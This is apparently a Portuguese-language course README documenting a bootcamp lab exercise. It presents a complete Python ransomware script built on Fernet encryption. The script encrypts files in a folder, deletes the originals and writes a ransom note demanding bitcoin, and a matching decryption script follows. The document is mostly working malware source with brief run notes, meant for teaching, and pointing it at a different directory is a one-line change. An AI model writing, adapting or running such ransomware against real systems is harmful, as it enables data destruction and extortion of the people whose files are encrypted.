# Curso-Santander-Ciber-seguran-a-do-zero-a-pratica-DIO-Desafio-Keylogger-e-Ransomware
Criando ambiente, implementando keylogger e Ransomware detectar, mitigar e nos proteger dos mesmos.
# Com as maquinas instaladas na maquinas virtuais.
# Na maquina kali, baixado visual Studio code e instalado.
Criado a pasta "malware" na maquina kali com o visual studio code
Criado a pasta Test_files dentro da pasta Malware com o visual studio code.
Criado o documento "senhas.txt" com o visual studio dentro da pasta malware com as informações "senha1: DIO_2025@hackers!#"
Criado o documento "dados_confidenciais" com o visual studio dentro da pasta malware com as informaçções "José Antonio
Vieira Filho
Cibersegurança Santander DIO_2026
"
No kali com o visual studio code aberto criado um novo arquivo na pasta "malware" com o nome "ransowmare.py",salvando o arquivo e inserindo dentro do mesmo a biblioteca de criptografia .
Inserido o codigo no terminal do visual studio code do arquivo "ransomware.py"
Codigo do ransomware 
"
from cryptography.fernet import Fernet
import os
import sys

PASTA = "test_files"
ARQUIVO_CHAVE = "chave.key"
ARQUIVO_RESGATE = "LEIA ISSO.txt"
EXTENSAO = ".encrypted"

def gerar_chave():
    if os.path.exists(ARQUIVO_CHAVE):
        print("Chave já existe — mantida para não perder acesso.")
        return
    with open(ARQUIVO_CHAVE, "wb") as f:
        f.write(Fernet.generate_key())
    print("Chave gerada.")

def carregar_chave():
    with open(ARQUIVO_CHAVE, "rb") as f:
        return f.read()

def encontrar_arquivos(diretorio):
    protegidos = {
        os.path.abspath(__file__),
        os.path.abspath(ARQUIVO_CHAVE),
        os.path.abspath(ARQUIVO_RESGATE),
    }
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.abspath(os.path.join(raiz, nome))
            if caminho in protegidos or caminho.endswith(EXTENSAO):
                continue
            lista.append(caminho)
    return lista

def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    with open(arquivo + EXTENSAO, "wb") as arq:   # grava o novo antes de apagar o original
        arq.write(f.encrypt(dados))
    os.remove(arquivo)

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    destino = arquivo[:-len(EXTENSAO)] if arquivo.endswith(EXTENSAO) else arquivo + ".restored"
    with open(destino, "wb") as arq:
        arq.write(f.decrypt(dados))
    os.remove(arquivo)

def criar_mensagem_resgate():
    with open(ARQUIVO_RESGATE, "w", encoding="utf-8") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço x e o comprovante.\n")
        f.write("Depois disso a chave será enviada para recuperar seus dados.\n")

def main(modo):
    if modo not in ("enc", "dec"):
        sys.exit("Uso: python ransomware.py [enc|dec]")

    gerar_chave()
    chave = carregar_chave()

    if modo == "enc":
        arquivos = encontrar_arquivos(PASTA)
        for arquivo in arquivos:
            try:
                criptografar_arquivo(arquivo, chave)
            except OSError as e:
                print(f"Falhou: {arquivo} ({e})")
        criar_mensagem_resgate()
        print(f"{len(arquivos)} arquivo(s) cifrado(s).")
    else:
        arquivos = encontrar_arquivos(PASTA)
        for arquivo in arquivos:
            try:
                descriptografar_arquivo(arquivo, chave)
            except Exception as e:
                print(f"Falhou: {arquivo} ({e})")
        print("Restauração concluída.")

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "enc")

"

      ao rodar o comando " python3 ransomware.py"
 no terminal do visual studio code os arquivos foram criptografados.

 no visual studio code criado o arquivo "descriptografar.py"
 dentro do arquivo colocado o codigo de desrciptografar.
 "
from cryptography.fernet import Fernet
import os

EXTENSAO = ".encrypted"

def carregar_chave():
    with open("chave.key", "rb") as f:
        return f.read()

def descriptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as arq:
        dados = arq.read()
    limpo = f.decrypt(dados)
    destino = arquivo[:-len(EXTENSAO)]
    with open(destino, "wb") as arq:
        arq.write(limpo)
    os.remove(arquivo)

def encontrar_arquivos(diretorio):
    return [
        os.path.join(raiz, nome)
        for raiz, _, arquivos in os.walk(diretorio)
        for nome in arquivos
        if nome.endswith(EXTENSAO)
    ]

def main():
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    if not arquivos:
        print("Nada a fazer: nenhum arquivo .encrypted encontrado.")
        return
    ok = falhas = 0
    for arquivo in arquivos:
        try:
            descriptografar_arquivo(arquivo, chave)
            ok += 1
        except Exception as e:
            falhas += 1
            print(f"Falhou: {arquivo} -> {type(e).__name__}")
    print(f"Restaurados: {ok} | Falhas: {falhas}")

if __name__ == "__main__":
    main()  "
no terminal do visual studio code rodado o comando "python3 descriptografar.py"
Resultados arquivos descriptografados
